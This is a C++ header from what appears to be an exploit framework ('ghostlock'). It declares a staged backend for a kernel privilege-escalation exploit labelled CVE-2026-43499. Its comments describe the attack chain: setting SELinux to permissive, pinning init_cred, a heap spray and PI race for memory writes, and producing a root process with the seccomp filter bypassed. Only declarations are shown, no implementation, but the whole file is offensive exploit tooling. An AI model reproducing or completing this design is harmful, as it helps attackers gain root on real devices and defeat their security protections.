#ifndef GHOSTLOCK_CVE2026_43499_BACKEND_HPP
#define GHOSTLOCK_CVE2026_43499_BACKEND_HPP

#include "memory/payload_builder.h"
#include "profile/model.h"
#include "route/backend_policy.hpp"
#include "route/component_catalog.hpp"
#include "session/exploit_session.hpp"
#include "session/stage_types.hpp"
#include "support/status.hpp"

namespace ghostlock::session::backend {
    /* ZeroWipe split of the upstream cve_2026_43499 backend (commit fb3b6a4).
     * The upstream single run() is exposed as separate stages so the app can
     * drive the fixed stage order with one timeout budget per stage:
     *   prepare -> seccomp -> trigger (W1) -> write (cred_pin + W2/W3)
     * The middleware policy is a template parameter, so each catalogued route
     * instantiates its own W1/W2/W3 code. The template definitions live in the
     * unit with explicit instantiations; callers only include this header. */
    struct Cve2026_43499Policy final {
        static constexpr runtime::BackendKind kind = runtime::BackendKind::Cve2026_43499;

        /* Stage 1: process setup and profile installation. */
        template <class Middleware>
        [[nodiscard]] static StageResult prepare_stage(ExploitSession &session,
                                                       const profile::kernel_offsets &decoded,
                                                       const char *debug_dir);

        /* Stage 2: verify the profile carries the seccomp fields W3 needs. */
        [[nodiscard]] static StageResult seccomp_stage(ExploitSession &session);

        /* Stage 3: W1 SELinux permissive plus the middleware scratch repair. */
        template <class Middleware>
        [[nodiscard]] static StageResult trigger_stage(ExploitSession &session);

        /* Stage 4: init_cred pin plus the W2/W3 chain. Continue means a rooted
         * child with the seccomp filter bypassed exists. */
        template <class Middleware>
        [[nodiscard]] static StageResult write_stage(ExploitSession &session,
                                                     VictimChain &chain);

        /* One route write: middleware resident fast path, else heap spray + PI
         * race. Public because the attack-function disassembly gate compares it
         * by symbol (cmp_disasm "do_one_write"). */
        template <class Middleware>
        [[nodiscard]] static Status attack_write(ExploitSession &session,
                                                 const memory::WriteRequest &request,
                                                 const char *desc);

        /* Stage: process setup and profile installation (middleware-free). */
        [[nodiscard]] static StageResult run_setup(ExploitSession &session,
                                                   const profile::kernel_offsets &decoded,
                                                   const char *debug_dir);
    };

    /* Availability is owned by component_catalog::backend_available(); the
     * execution policy carries only the id. The declared identity and this
     * policy must name the same backend. */
    static_assert(Cve2026_43499Policy::kind == runtime::backend::Cve2026_43499::kind);
    static_assert(runtime::backend_available(Cve2026_43499Policy::kind));
} // namespace ghostlock::session::backend

#endif
